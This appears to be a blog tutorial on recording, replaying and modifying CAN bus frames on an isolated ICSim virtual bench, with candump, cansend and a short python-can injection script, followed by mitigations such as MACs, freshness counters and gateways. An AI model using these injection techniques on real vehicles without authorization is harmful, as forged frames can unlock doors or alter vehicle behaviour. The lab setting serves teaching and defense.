---
title: "CAN Replay and Message Injection on a Live Bench"
description: "Recording, correlating, and replaying CAN frames on an isolated ICSim bench to show why classic CAN trusts every sender."
category: "car-hacking"
date: 2026-09-05
tags: ["can-bus", "replay-attack", "automotive"]
featured: false
draft: false
---

A CAN replay attack records legitimate frames between ECUs and retransmits them later to trigger an action — for example, unlocking a door without the key. Classic CAN has no encryption, sender identity, or freshness check, so a recorded frame stays valid indefinitely. This walkthrough uses an isolated ICSim bench to capture traffic, correlate a frame with a visible state change, replay it, and vary one byte to see how strictly the receiver validates input.

## Overview

Every frame on a CAN bus is broadcast: any connected node can read it, and any node can transmit an identifier belonging to another device. An attacker only needs bus access — OBD-II port, exposed harness, or compromised gateway — and a way to observe traffic. Three properties make replay practical:

- **No encryption** — payloads are readable on the wire.
- **No source identity** — receivers cannot distinguish a legitimate ECU from an impostor.
- **No freshness check** — old frames are accepted as current.

Modern vehicles add authentication and gateways that block this, so learn the mechanics on a bench first.

## Bench and tooling

The target is a virtual CAN bus running ICSim, the instrument-cluster simulator from OpenGarages, plus `can-utils`. Nothing here touches a real vehicle. Create and bring up the interface:

```bash
sudo modprobe vcan
sudo ip link add dev vcan0 type vcan
sudo ip link set up vcan0
```

Start the simulator in one terminal and its controls in another:

```bash
./icsim vcan0
./controls vcan0
```

For capture and injection, `can-utils` provides `candump`, `cansend`, `canplayer`, and `cansniffer`. SavvyCAN, Kayak, or Wireshark help turn a log into a timeline. Physically, use a SocketCAN-compatible USB-CAN adapter and an OBD-II breakout; CAN-High and CAN-Low normally land on pins 6 and 14.

## Walkthrough

### 1. Capture a baseline

Start logging before touching any control:

```bash
candump -l vcan0
```

Leave it idle for 20–30 seconds. The log shows periodic frames with stable identifiers and changing counter bytes. Keep this baseline as the normal state for comparison.

### 2. Correlate a frame with an action

Press one control at a time — left turn signal or door lock — and watch the live stream. Frames whose identifier stays constant while one byte flips are the interesting ones. Toggle the control to confirm the correlation, then record the identifier, DLC, and payload. In the examples below, `123` and the payload bytes are placeholders; substitute the frame you actually observed.

```text
 can0  123   [8]  00 00 00 00 00 01 00 00
 can0  123   [8]  00 00 00 00 00 00 00 00
```

### 3. Replay the recorded frame

Put the simulator back into a known state using the controls, then stop interacting with the UI. Send the recorded payload:

```bash
cansend vcan0 123#0000000000000100
```

If the state changes while the controls are untouched, the receiver accepted a recorded frame. Repeat to show the result is deterministic; a second `candump` terminal gives a timestamped record.

### 4. Modify one field

Replay proves the frame is trusted; modification probes how the receiver interprets it. Change one byte:

```bash
cansend vcan0 123#0000000000000001
```

The same experiment is easy to script with `python-can` when iterating over byte positions:

```python
import can

recorded = bytes.fromhex("0000000000000100")
modified = recorded[:-1] + bytes([recorded[-1] ^ 0x01])

with can.Bus(channel="vcan0", interface="socketcan") as bus:
    bus.send(can.Message(
        arbitration_id=0x123,
        data=modified,
        is_extended_id=False,
    ))
```

Not every bit maps to a visible action. The receiver may require a specific pattern, checksum, or counter — a useful result, because it shows where application logic, not the CAN protocol, is the only obstacle.

### 5. Record the evidence

For each experiment, document the baseline state, exact frame sent, observed state, and the absence of a legitimate control input. A before/after screenshot plus the `candump` log reproduces the finding; on a real engagement, include the authorization scope and access path.

## Detection and prevention

Manufacturers cannot retrofit authentication into classic CAN frames, so protections are layered around them. The main controls are:

- **Message authentication** — a MAC over identifier, payload, and freshness, typically AES-128 or an HMAC, sometimes with truncated tags expanded from synchronized state.
- **Freshness counters** — a monotonic counter or timestamp inside the MAC; replayed frames fail because the receiver expects a newer value.
- **Split-frame authentication** — CANAuth keeps functional data in one frame and sends the signature in a linked frame.
- **UDS SecurityAccess** — a challenge-response exchange gates privileged diagnostic actions such as firmware flashing.
- **Secure gateways** — automotive Ethernet uses TLS or IPsec to back-end services, and a central gateway filters traffic onto local CAN buses.
- **Secure boot and HSMs** — signed firmware and tamper-resistant key storage prevent modified code and key extraction.

Segmentation, filtering, and intrusion detection raise the cost further, but they do not make an unauthenticated bus trustworthy; physical access controls still matter.

## Key takeaways

- Replay works because classic CAN frames are broadcast, unauthenticated, and not tied to a freshness value.
- Capture a baseline, correlate one frame with one action, then replay before attempting modification.
- Changing a single byte distinguishes a simple receiver from one that validates counters or checksums.
- Authentication, freshness counters, gateways, and hardware-backed keys are the real mitigations.
- Test only on an isolated bench or a vehicle you own or have explicit written authorization to assess.
